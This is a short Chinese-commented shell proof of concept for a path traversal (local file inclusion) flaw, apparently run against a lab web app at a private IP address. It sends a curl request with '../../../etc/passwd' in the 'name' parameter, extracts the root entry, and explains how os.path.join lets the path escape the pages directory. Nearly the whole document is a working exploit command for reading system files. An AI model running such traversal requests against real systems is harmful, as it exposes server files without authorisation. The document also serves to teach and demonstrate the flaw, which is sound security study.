# POC 1: 路径遍历读取系统文件
# 漏洞编号: LFI-01
# 攻击目标: /page?name=../../../etc/passwd
echo "========== POC 1: 路径遍历读取 /etc/passwd =========="
echo ""
curl -s "http://192.168.40.129:5000/page?name=../../../etc/passwd" | grep -oP "^root:.*"
echo ""
echo "【原理】"
echo "os.path.join('pages', '../../../etc/passwd')"
echo "→ pages/../../../etc/passwd"
echo "→ 穿越到 /etc/passwd"
